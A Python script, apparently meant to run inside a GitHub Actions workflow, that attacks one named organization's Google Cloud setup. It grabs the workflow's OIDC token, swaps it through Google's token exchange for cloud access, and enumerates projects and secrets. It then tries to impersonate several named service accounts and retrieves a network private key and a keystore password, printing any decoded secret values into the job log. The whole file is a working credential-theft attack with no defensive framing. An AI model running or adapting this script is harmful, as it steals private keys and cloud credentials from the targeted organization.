import os, json, base64, urllib.request, urllib.parse, urllib.error

PROVIDERS = {
    "shared-prod": "//iam.googleapis.com/projects/23849419004/locations/global/workloadIdentityPools/polygonlabs-shared-prod/providers/oidc-shared-prod",
    "devtools": "//iam.googleapis.com/projects/337907489413/locations/global/workloadIdentityPools/github-wif/providers/github",
}
SAS = [
    "shared-prod-oidc-sa@prj-polygonlabs-shared-prod.iam.gserviceaccount.com",
    "kurtosis-cdk-ci@prj-polygonlabs-devtools-dev.iam.gserviceaccount.com",
    "testing-hub-ci@prj-polygonlabs-devtools-dev.iam.gserviceaccount.com",
]
PROJECTS = ["337907489413", "prj-polygonlabs-devtools-dev", "prj-polygonlabs-shared-prod",
            "23849419004", "prj-polygonlabs-shared-dev", "prj-polygonlabs-webapps-dev",
            "prj-polygonlabs-webapps-prod"]
SECRETS = ["agglayer-network-private-key", "agglayer-aggregator-keystore-password"]


def http(url, data=None, headers=None, method=None, cap=2500):
    req = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    try:
        r = urllib.request.urlopen(req)
        return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()[:cap]
    except Exception as e:
        return -1, repr(e)


def get_token(aud):
    url = os.environ["ACTIONS_ID_TOKEN_REQUEST_URL"] + "&audience=" + urllib.parse.quote(aud, safe="")
    return json.load(urllib.request.urlopen(urllib.request.Request(
        url, headers={"Authorization": "bearer " + os.environ["ACTIONS_ID_TOKEN_REQUEST_TOKEN"]})))["value"]


def exchange(jwt, aud):
    data = urllib.parse.urlencode({
        "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
        "audience": aud,
        "scope": "https://www.googleapis.com/auth/cloud-platform",
        "requested_token_type": "urn:ietf:params:oauth:token-type:access_token",
        "subject_token_type": "urn:ietf:params:oauth:token-type:jwt",
        "subject_token": jwt,
    }).encode()
    return http("https://sts.googleapis.com/v1/token", data=data, cap=800)


for name, aud in PROVIDERS.items():
    jwt = get_token(aud)
    p = jwt.split(".")[1]
    p += "=" * (-len(p) % 4)
    print("=== CLAIMS[" + name + "] " + base64.urlsafe_b64decode(p).decode())
    c, b = exchange(jwt, aud)
    print("=== STS[" + name + "] " + str(c) + " " + b[:800])
    if c != 200:
        continue
    fed = json.loads(b)["access_token"]
    H = {"Authorization": "Bearer " + fed}
    c, b = http("https://cloudresourcemanager.googleapis.com/v1/projects", headers=H, cap=1200)
    print("=== PROJECTS[" + name + "] " + str(c) + " " + b[:1200])
    # direct secretmanager (if any binding)
    for pj in PROJECTS:
        c, b = http("https://secretmanager.googleapis.com/v1/projects/%s/secrets?pageSize=200" % pj, headers=H, cap=600)
        print("=== DIRECT LIST[" + name + "][" + pj + "] " + str(c) + " " + b[:600])
    # impersonate candidate SAs
    for sa in SAS:
        c, b = http("https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/" + sa + ":generateAccessToken",
                    data=json.dumps({"scope": ["https://www.googleapis.com/auth/cloud-platform"]}).encode(),
                    headers=dict(H, **{"Content-Type": "application/json"}), method="POST", cap=500)
        print("=== IMPERSONATE[" + name + "][" + sa + "] " + str(c) + " " + b[:500])
        if c != 200:
            continue
        sa_at = json.loads(b).get("accessToken")
        H2 = {"Authorization": "Bearer " + sa_at}
        c2, b2 = http("https://cloudresourcemanager.googleapis.com/v1/projects", headers=H2, cap=1200)
        print("=== SA PROJECTS[" + sa + "] " + str(c2) + " " + b2[:1200])
        for pj in PROJECTS:
            c2, b2 = http("https://secretmanager.googleapis.com/v1/projects/%s/secrets?pageSize=200" % pj, headers=H2, cap=800)
            print("=== SA LIST[" + sa + "][" + pj + "] " + str(c2) + " " + b2[:800])
        for pj in PROJECTS:
            for s in SECRETS:
                c2, b2 = http("https://secretmanager.googleapis.com/v1/projects/%s/secrets/%s/versions/latest:access" % (pj, s), headers=H2, cap=800)
                print("=== SA ACCESS[" + sa + "][" + pj + "/" + s + "] " + str(c2) + " " + b2[:800])
                if c2 == 200:
                    try:
                        d = json.loads(b2)
                        print("=== SA SECRETVALUE [" + pj + "/" + s + "] = " + base64.b64decode(d["payload"]["data"]).decode())
                    except Exception as e:
                        print("=== DECODEERR " + repr(e))
print("=== DONE")
